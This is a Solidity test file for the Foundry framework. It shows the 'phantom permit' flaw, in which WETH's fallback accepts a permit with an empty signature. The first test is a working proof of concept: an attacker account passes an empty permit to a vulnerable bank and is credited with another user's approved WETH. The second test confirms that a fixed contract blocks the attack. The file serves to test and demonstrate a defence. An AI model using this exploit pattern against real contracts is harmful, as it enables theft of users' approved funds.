// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

import {Test} from "forge-std/Test.sol";
import {WETH, ERC20Bank, ERC20BankFixed} from "../src/WethPermit.sol";

contract WethPermitTest is Test {
    WETH weth;
    address alice = makeAddr("alice");
    address eve = makeAddr("eve");

    function setUp() public {
        weth = new WETH();
        deal(alice, 10 ether);
        vm.prank(alice);
        weth.deposit{value: 10 ether}();
    }

    function test_PhantomPermitStealsApprovedFunds() public {
        ERC20Bank bank = new ERC20Bank(address(weth));

        // Alice once gave the bank an unlimited approval and deposited a little
        vm.startPrank(alice);
        weth.approve(address(bank), type(uint256).max);
        bank.deposit(1 ether);
        vm.stopPrank();

        // Eve "permits" with an empty signature - WETH's fallback swallows it
        vm.prank(eve);
        bank.depositWithPermit(alice, eve, 9 ether, 0, 0, "", "");

        assertEq(weth.balanceOf(alice), 0);
        assertEq(bank.balanceOf(eve), 9 ether, "Eve is credited with Alice's WETH");
    }

    function test_FixedBankOnlyCreditsOwner() public {
        ERC20BankFixed bank = new ERC20BankFixed(address(weth));
        vm.prank(alice);
        weth.approve(address(bank), type(uint256).max);

        vm.prank(eve);
        bank.depositWithPermit(alice, 9 ether, 0, 0, "", "");

        assertEq(bank.balanceOf(eve), 0);
        assertEq(bank.balanceOf(alice), 9 ether, "funds stay Alice's");
    }
}
